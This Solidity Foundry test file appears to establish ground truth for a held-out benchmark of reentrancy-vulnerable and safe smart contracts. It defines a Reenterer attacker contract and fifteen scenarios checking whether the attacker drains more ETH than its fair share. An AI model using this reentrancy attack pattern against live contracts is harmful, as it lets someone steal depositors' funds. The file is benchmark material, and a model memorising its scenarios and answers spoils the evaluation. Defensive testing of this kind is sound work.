// SPDX-License-Identifier: MIT
pragma solidity ^0.8.19;

// истина для отложенного набора устанавливается исполнением: каждый контракт
// разворачивается, честные участники вносят средства, затем контракт-атакующий
// повторно входит в ту же функцию. уязвим = итог атакующего больше честного итога
// (старт минус вложенное плюс причитающееся по правилам контракта).
// запуск: см. ../run_truth.sh

import "forge-std/Test.sol";
import {SavingsBank as C01v} from "../h01_bank_close_vuln.sol";
import {SavingsBank as C01s} from "../h01_bank_close_safe.sol";
import {EnglishAuction as C02v} from "../h02_auction_reclaim_vuln.sol";
import {EnglishAuction as C02s} from "../h02_auction_reclaim_safe.sol";
import {Raffle as C03v} from "../h03_raffle_prize_vuln.sol";
import {Raffle as C03s} from "../h03_raffle_prize_safe.sol";
import {Escrow as C04v} from "../h04_escrow_refund_vuln.sol";
import {Escrow as C04s} from "../h04_escrow_refund_safe.sol";
import {VestingVault as C05v} from "../h05_vesting_release_vuln.sol";
import {VestingVault as C05s} from "../h05_vesting_release_safe.sol";
import {StakingRewards as C06v} from "../h06_staking_rewards_vuln.sol";
import {StakingRewards as C06s} from "../h06_staking_rewards_safe.sol";
import {DividendClub as C07v} from "../h07_dividend_claim_vuln.sol";
import {DividendClub as C07s} from "../h07_dividend_claim_safe.sol";
import {TipJar as C08v} from "../h08_tipjar_cashout_vuln.sol";
import {TipJar as C08s} from "../h08_tipjar_cashout_safe.sol";
import {Crowdfund as C09v} from "../h09_crowdfund_refund_vuln.sol";
import {Crowdfund as C09s} from "../h09_crowdfund_refund_safe.sol";
import {TicketOffice as C10v} from "../h10_tickets_batch_vuln.sol";
import {CashbackShop as C11v} from "../h11_cashback_hook_vuln.sol";
import {Marketplace as C12v} from "../h12_market_payout_vuln.sol";
import {Subscriptions as C13s} from "../h13_subscription_cancel_safe.sol";
import {DonationBox as C14s} from "../h14_donation_sweep_safe.sol";
import {Payroll as C15s} from "../h15_payroll_collect_safe.sol";

// атакующий: при получении управления (перевод ETH или вызов любого его метода)
// повторяет заданный вызов цели, пока не исчерпана глубина
contract Reenterer {
    address public target;
    bytes public again;
    uint256 public left;

    // обычный вызов без повторного входа (подготовка)
    function act(address t, uint256 value, bytes memory data) external {
        (bool ok, ) = t.call{value: value}(data);
        require(ok, "prep failed");
    }

    function attack(address t, bytes memory entry, bytes memory again_, uint256 depth) external returns (bool ok) {
        target = t;
        again = again_;
        left = depth;
        (ok, ) = t.call(entry);   // неудача входа — законный исход: атака не прошла
        left = 0;
    }

    fallback() external payable {
        if (left > 0) {
            left -= 1;
            (bool ok, ) = target.call(again);
            ok;
        }
    }
}

contract HoldoutTruth is Test {
    uint256 constant S = 5 ether;   // у атакующего на старте
    Reenterer att;
    address a;                      // адрес атакующего
    address alice = address(0xA11CE);
    address bob = address(0xB0B);

    function setUp() public {
        att = new Reenterer();
        a = address(att);
        vm.deal(a, S);
        vm.deal(alice, 100 ether);
        vm.deal(bob, 100 ether);
        vm.deal(address(this), 100 ether);
    }

    // вызов от имени честного участника
    function as_(address who, address c, uint256 value, bytes memory data) internal {
        vm.prank(who);
        (bool ok, ) = c.call{value: value}(data);
        require(ok, "honest call failed");
    }

    function sig(string memory s) internal pure returns (bytes memory) {
        return abi.encodeWithSignature(s);
    }

    // каждая функция-сценарий возвращает (итог атакующего, честный итог)

    // h01 банк
    function h01(address c) internal returns (uint256, uint256) {
        as_(alice, c, 10 ether, sig("open()"));
        att.act(c, 1 ether, sig("open()"));
        att.attack(c, sig("closeAccount()"), sig("closeAccount()"), 3);
        return (a.balance, S);
    }
    function test_h01_vuln() public { (uint256 g, uint256 f) = h01(address(new C01v())); assertGt(g, f); }
    function test_h01_safe() public { (uint256 g, uint256 f) = h01(address(new C01s())); assertLe(g, f); }

    // h02 аукцион: ставку атакующего перебивают, он забирает её назад
    function h02(address c) internal returns (uint256, uint256) {
        att.act(c, 1 ether, sig("bid()"));
        as_(alice, c, 2 ether, sig("bid()"));
        as_(bob, c, 5 ether, sig("bid()"));
        att.attack(c, sig("reclaim()"), sig("reclaim()"), 3);
        return (a.balance, S);
    }
    function test_h02_vuln() public { (uint256 g, uint256 f) = h02(address(new C02v(1 days))); assertGt(g, f); }
    function test_h02_safe() public { (uint256 g, uint256 f) = h02(address(new C02s(1 days))); assertLe(g, f); }

    // h03 лотерея: атакующий честно выиграл круг 0, в контракте лежат билеты круга 1
    function h03(address c) internal returns (uint256, uint256) {
        as_(alice, c, 1 ether, sig("buyTicket()"));
        as_(bob, c, 1 ether, sig("buyTicket()"));
        att.act(c, 1 ether, sig("buyTicket()"));
        as_(address(this), c, 0, abi.encodeWithSignature("draw(uint256)", 2));
        for (uint256 i = 0; i < 3; i++) {
            as_(alice, c, 1 ether, sig("buyTicket()"));
            as_(bob, c, 1 ether, sig("buyTicket()"));
        }
        bytes memory claim = abi.encodeWithSignature("claimPrize(uint256)", 0);
        att.attack(c, claim, claim, 2);
        return (a.balance, S - 1 ether + 3 ether);
    }
    function test_h03_vuln() public { (uint256 g, uint256 f) = h03(address(new C03v())); assertGt(g, f); }
    function test_h03_safe() public { (uint256 g, uint256 f) = h03(address(new C03s())); assertLe(g, f); }

    // h04 эскроу: сделка атакующего имеет номер 1
    function h04(address c) internal returns (uint256, uint256) {
        as_(alice, c, 10 ether, abi.encodeWithSignature("open(address,uint256)", bob, 1 days));
        att.act(c, 1 ether, abi.encodeWithSignature("open(address,uint256)", bob, 1 days));
        vm.warp(block.timestamp + 2 days);
        bytes memory refund = abi.encodeWithSignature("refund(uint256)", 1);
        att.attack(c, refund, refund, 3);
        return (a.balance, S);
    }
    function test_h04_vuln() public { (uint256 g, uint256 f) = h04(address(new C04v())); assertGt(g, f); }
    function test_h04_safe() public { (uint256 g, uint256 f) = h04(address(new C04s())); assertLe(g, f); }

    // h05 вестинг: за половину срока созрел 1 из 2 ETH
    function h05(address c) internal returns (uint256, uint256) {
        as_(alice, c, 10 ether, abi.encodeWithSignature("fund(address,uint64)", bob, uint64(100 days)));
        att.act(c, 2 ether, abi.encodeWithSignature("fund(address,uint64)", a, uint64(100 days)));
        vm.warp(block.timestamp + 50 days);
        att.attack(c, sig("release()"), sig("release()"), 3);
        return (a.balance, S - 2 ether + 1 ether);
    }
    function test_h05_vuln() public { (uint256 g, uint256 f) = h05(address(new C05v())); assertGt(g, f); }
    function test_h05_safe() public { (uint256 g, uint256 f) = h05(address(new C05s())); assertLe(g, f); }

    // h06 стейкинг: за 10 суток на 1 ETH набежало 0.1 ETH
    function h06(address c) internal returns (uint256, uint256) {
        as_(address(this), c, 5 ether, sig("fundRewards()"));
        as_(alice, c, 10 ether, sig("stake()"));
        att.act(c, 1 ether, sig("stake()"));
        vm.warp(block.timestamp + 10 days);
        att.attack(c, sig("claimRewards()"), sig("claimRewards()"), 5);
        return (a.balance, S - 1 ether + 0.1 ether);
    }
    function test_h06_vuln() public { (uint256 g, uint256 f) = h06(address(new C06v())); assertGt(g, f); }
    function test_h06_safe() public { (uint256 g, uint256 f) = h06(address(new C06s())); assertLe(g, f); }

    // h07 пайщики: у атакующего 1 пай из 4, выручка 4 ETH
    function h07(address c) internal returns (uint256, uint256) {
        as_(alice, c, 3 ether, sig("buyShares()"));
        att.act(c, 1 ether, sig("buyShares()"));
        as_(bob, c, 4 ether, "");
        att.attack(c, sig("claim()"), sig("claim()"), 3);
        return (a.balance, S - 1 ether + 1 ether);
    }
    function test_h07_vuln() public { (uint256 g, uint256 f) = h07(address(new C07v())); assertGt(g, f); }
    function test_h07_safe() public { (uint256 g, uint256 f) = h07(address(new C07s())); assertLe(g, f); }

    // h08 чаевые: атакующему оставили 1 ETH
    function h08(address c) internal returns (uint256, uint256) {
        as_(alice, c, 10 ether, abi.encodeWithSignature("tip(address)", bob));
        as_(alice, c, 1 ether, abi.encodeWithSignature("tip(address)", a));
        bytes memory out = abi.encodeWithSignature("cashOut(uint256)", 1 ether);
        att.attack(c, out, out, 3);
        return (a.balance, S + 1 ether);
    }
    function test_h08_vuln() public { (uint256 g, uint256 f) = h08(address(new C08v())); assertGt(g, f); }
    function test_h08_safe() public { (uint256 g, uint256 f) = h08(address(new C08s())); assertLe(g, f); }

    // h09 краудфандинг: цель не достигнута, идёт возврат
    function h09(address c) internal returns (uint256, uint256) {
        as_(alice, c, 10 ether, sig("pledge()"));
        att.act(c, 1 ether, sig("pledge()"));
        vm.warp(block.timestamp + 8 days);
        bytes memory refund = abi.encodeWithSignature("refund(uint256)", 1 ether);
        att.attack(c, refund, refund, 3);
        return (a.balance, S);
    }
    function test_h09_vuln() public { (uint256 g, uint256 f) = h09(address(new C09v(100 ether, 7 days))); assertGt(g, f); }
    function test_h09_safe() public { (uint256 g, uint256 f) = h09(address(new C09s(100 ether, 7 days))); assertLe(g, f); }

    // h10 билеты: у атакующего два билета, событие отменено
    function test_h10_vuln() public {
        address c = address(new C10v(1 ether));
        for (uint256 i = 0; i < 5; i++) {
            as_(alice, c, 1 ether, sig("buy()"));
            as_(bob, c, 1 ether, sig("buy()"));
        }
        att.act(c, 1 ether, sig("buy()"));
        att.act(c, 1 ether, sig("buy()"));
        as_(address(this), c, 0, sig("cancelEvent()"));
        att.attack(c, sig("refundTickets()"), sig("refundTickets()"), 3);
        assertGt(a.balance, S);
    }

    // h11 кэшбэк: вход идёт через уведомление onCashback, а не через получение ETH
    function test_h11_vuln() public {
        address c = address(new C11v());
        as_(alice, c, 20 ether, sig("buy()"));
        att.act(c, 1 ether, sig("buy()"));
        att.attack(c, sig("claimCashback()"), sig("claimCashback()"), 3);
        assertGt(a.balance, S - 1 ether + 0.1 ether);
    }

    // h12 маркетплейс: повторный вход в ту же функцию с другим получателем (кошелёк атакующего)
    function test_h12_vuln() public {
        address c = address(new C12v());
        address wallet = address(0xBAD);
        as_(alice, c, 0, abi.encodeWithSignature("list(uint256)", 10 ether));
        as_(bob, c, 10 ether, abi.encodeWithSignature("buy(uint256)", 0));
        att.act(c, 0, abi.encodeWithSignature("list(uint256)", 1 ether));
        att.act(c, 1 ether, abi.encodeWithSignature("buy(uint256)", 1));
        att.attack(
            c,
            abi.encodeWithSignature("withdrawProceeds(address)", a),
            abi.encodeWithSignature("withdrawProceeds(address)", wallet),
            1
        );
        assertGt(a.balance + wallet.balance, S);
    }

    // h13 подписки: атака откатывается, обычная отмена после неё возвращает ровно своё
    function test_h13_safe() public {
        address c = address(new C13s());
        as_(alice, c, 10 ether, abi.encodeWithSignature("subscribe(uint256)", 100));
        att.act(c, 1 ether, abi.encodeWithSignature("subscribe(uint256)", 10));
        att.attack(c, sig("cancel()"), sig("cancel()"), 3);
        assertLe(a.balance, S);
        att.attack(c, sig("cancel()"), sig("cancel()"), 1);
        assertLe(a.balance, S);
        att.attack(c, sig("cancel()"), "", 0);
        assertEq(a.balance, S);
        assertEq(c.balance, 10 ether);
    }

    // h14 пожертвования: всё уходит фонду, атакующему ничего
    function test_h14_safe() public {
        address charity = address(0xC4A717);
        address c = address(new C14s(payable(charity)));
        as_(alice, c, 10 ether, sig("donate()"));
        att.act(c, 1 ether, sig("donate()"));
        att.attack(c, sig("sweep()"), sig("sweep()"), 3);
        assertLe(a.balance, S - 1 ether);
        assertEq(charity.balance, 11 ether);
    }

    // h15 зарплата: атакующему начислен 1 ETH, больше он не получает
    function test_h15_safe() public {
        address c = address(new C15s());
        as_(address(this), c, 10 ether, abi.encodeWithSignature("accrue(address)", alice));
        as_(address(this), c, 1 ether, abi.encodeWithSignature("accrue(address)", a));
        att.attack(c, sig("collect()"), sig("collect()"), 3);
        assertLe(a.balance, S + 1 ether);
        assertEq(a.balance, S + 1 ether);
        assertEq(c.balance, 10 ether);
    }
}
